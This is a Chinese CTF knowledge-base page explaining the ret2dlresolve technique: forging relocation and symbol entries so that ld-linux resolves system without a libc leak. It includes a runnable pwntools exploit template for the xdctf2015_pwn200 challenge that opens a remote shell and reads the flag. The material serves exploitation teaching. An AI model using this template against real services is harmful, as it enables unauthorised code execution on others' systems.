---
id: pwn-ret2dlresolve
name: ret2dlresolve 伪造重定位解析
description: PWN · 知识域。无 libc 泄露、无 system/bin_sh 导入时伪造动态重定位表让 ld-linux 自行解析出任意函数。标签:**Ret2dlresolve**、**Partial RELRO**、**VERSYM 绕过**、**lazy binding**。
tags: [hello-ctf, pwn]
stage: index
domain: [pwn]
phase: expert
---

# ret2dlresolve 伪造重定位解析

> PWN · 知识域。无 libc 泄露、无 system/bin_sh 导入时伪造动态重定位表让 ld-linux 自行解析出任意函数。标签:**Ret2dlresolve**、**Partial RELRO**、**VERSYM 绕过**、**lazy binding**。

## 触发特征

- Partial RELRO(可伪造重定位;Full RELRO 会把 GOT 置只读、`DT_JMPREL` 仍可读但要换打法)。
- 无 PIE、无 libc 泄露、二进制**没有导入 `system`、没有 `/bin/sh` 字符串**(ret2libc 无从下手时)。
- NX 开。32 位最常见(64 位也行,但结构对齐更繁琐,详见「64 位」)。
- 典型例题:xdctf2015_pwn200(i386、NX、Partial RELRO、偏移 112、无 system/无 bin_sh)。

## 原理(32 位)

第一次调用 `system` 时 PLT 走 lazy binding:跳 `plt0` → `push link_map; jmp dl_runtime_resolve(link_map, reloc_index)`。我们**伪造一条 Elf32_Rel + Elf32_Sym 到可写段**,让 `reloc_index` 指向它,`st_name` 指向我们自己写的 `"system"` 字符串,ld-linux 就会把 `system` 解析出来并跳转过去——全程不需要知道 libc 基址。

结构(放可写页):

```
data_addr + 0x00: "system\0"        (st_name 指向这里)
data_addr + 0x0c: Elf32_Sym(16B)    st_name / st_value / st_size / st_info=0 / st_other=0 / st_shndx=0
data_addr + 0x1c: Elf32_Rel(8B)     r_offset=可写地址(resolution 结果写这里) / r_info=(symidx<<8)|7
data_addr + 0x24: "/bin/sh\0"       (system 的实参)
```

两段式 ROP:

```
stage1 = b'A'*112 + read(0, data_addr, n) + pop3ret + plt0 + reloc_index + junk + binsh_addr
stage2 = 上面的伪造结构(第二次 read 读进 data_addr)
```

关键点:

- `read@plt` 的 3 个栈参(fd/buf/count)用 `pop3-ret` 或 `add esp,12; ret` 清掉,esp 才能正好落在 `plt0` 上。pwntools 会自动挑(如 `add esp,8; pop ebx; ret` 恰好清 12 字节)。
- `st_info=0`(STB_LOCAL)没问题:glibc 的 `_dl_fixup` 走 `l->l_scope`(主程序+libc 全局作用域),照样在 libc 里搜到 `system`。
- `resolution_addr`(r_offset)默认 = `data_addr`,dl_resolve 是**最后**才把解析结果写回 r_offset,覆盖伪造结构无害。

## VERSYM 坑(做不出来的主因)

伪造符号下标 `symidx = (sym_addr - symtab)/16` 很大,导致版本检查读 `vernum[symidx]`:

```c
ElfW(Half) ndx = vernum[ELFW(R_SYM)(reloc->r_info)] & 0x7fff;
version = &l->l_versions[ndx];
if (version->hash == 0) version = NULL;   // ndx 越界 -> 解引用崩溃
```

naive 的 data_addr 会让 `vernum[2*symidx]` 落到 `.eh_frame` 里的垃圾值(如 0x442C),`l_versions[ndx]` 越界 → **在 ld-linux 里 segfault**(core 落在 `ld-2.xx.so`,不是我们的 ROP)。修法:**扫描可写页选一个 `data_addr`,让 `vernum[2*symidx]` 恰好读到 0**(ndx=0 且 `l_versions[0].hash==0` → version=NULL 正常解析)。pwntools `Ret2dlresolvePayload` 不替你处理这个,要自己扫。

## 完整模板(可直接跑,附 VERSYM 扫描)

```python
import struct, time
from pwn import *

context.arch = 'i386'; context.os = 'linux'
elf = ELF('./bof')

versym = elf.dynamic_value_by_tag('DT_VERSYM')
symtab = elf.dynamic_value_by_tag('DT_SYMTAB')
jmprel = elf.dynamic_value_by_tag('DT_JMPREL')
raw = elf.data

def read16(addr):
    for seg in elf.segments:
        if seg.header.p_vaddr <= addr < seg.header.p_vaddr + seg.header.p_filesz:
            off = seg.header.p_offset + (addr - seg.header.p_vaddr)
            return u16(raw[off:off+2])
    return None

# 1) 扫描 VERSYM 安全点:vernum[2*symidx] 读 0 或 1(hash==0)
data_addr = None
for da in range(0x804a080, 0x804b000 - 0x100, 0x10):   # 可写页内、避开 GOT
    idx = (da + 7 - symtab + 15) // 16                 # Elf32_Sym 对齐
    sym_addr = symtab + 16 * idx
    rel_addr = jmprel + 8 * ((sym_addr + 16 - jmprel + 7) // 8)
    v = read16(versym + 2 * idx)
    if v is not None and (v & 0x7fff) in (0, 1) and rel_addr + 8 <= 0x804b000:
        data_addr = da
        break

dl = Ret2dlresolvePayload(elf, symbol='system', args=['/bin/sh'], data_addr=data_addr)
rop = ROP(elf)
rop.read(0, dl.data_addr, len(dl.payload))   # 第二次 read 读进伪造结构
rop.ret2dlresolve(dl)

io = remote(host, port, ssl=True, sni=host)
io.recvuntil(b'Welcome to XDCTF2015~!\n')
io.send(b'A' * 112 + rop.chain())   # 两段式必须分开送(见下)
time.sleep(0.3)
io.send(dl.payload)
io.sendline(b'cat /flag')
io.interactive()
```

两段式要**分开 send**并加小 sleep:vuln 的 `read(0,buf,0x100)` 会一次吞掉 stage1+stage2(加起来 <256),导致第二次 `read` 空等。分开发送 + sleep 保证 stage1 只被 vuln 的 read 吃掉、stage2 只被 ROP 的 read 吃掉。

## 64 位

结构是 Elf64_Sym(24B)/Elf64_Rela(24B,含 `r_addend`),`reloc_index` 语义在部分实现里是「下标」而非「偏移」,且需要处理 `.gnu.version` 与 `DT_VERSYM` 对齐;`ret2dlresolve` 打不通时优先用 `Ret2dlresolvePayload` 生成结构、自己补 VERSYM 扫描与栈对齐(64 位函数入口 `movaps` 需 16 字节对齐)。目标函数是 `system` 时注意 64 位用 `rdi` 传 `/bin/sh`,Ret2dlresolvePayload 的 `args=['/bin/sh']` 已处理。

## 转向

- 有 libc 泄露 → [栈漏洞利用](stack-exploit.md) 的 Ret2libc;Full RELRO 且能改 GOT → 改 `__free_hook`/FSOP → [IO_FILE利用](other-pwn.md);堆上写 → [堆漏洞利用](heap-exploit.md)。

## 例题

xdctf2015_pwn200:上述模板原样打通(偏移 112,`plt0=0x8048370`,`data_addr=0x804a090` 等 27 个 VERSYM 安全点之一),`cat /flag` 直接出 flag。若不用 VERSYM 扫描而随手指定 `data_addr=0x804a800`,会在 ld-linux 里崩——这正是「有题解也做不出来」的典型原因。
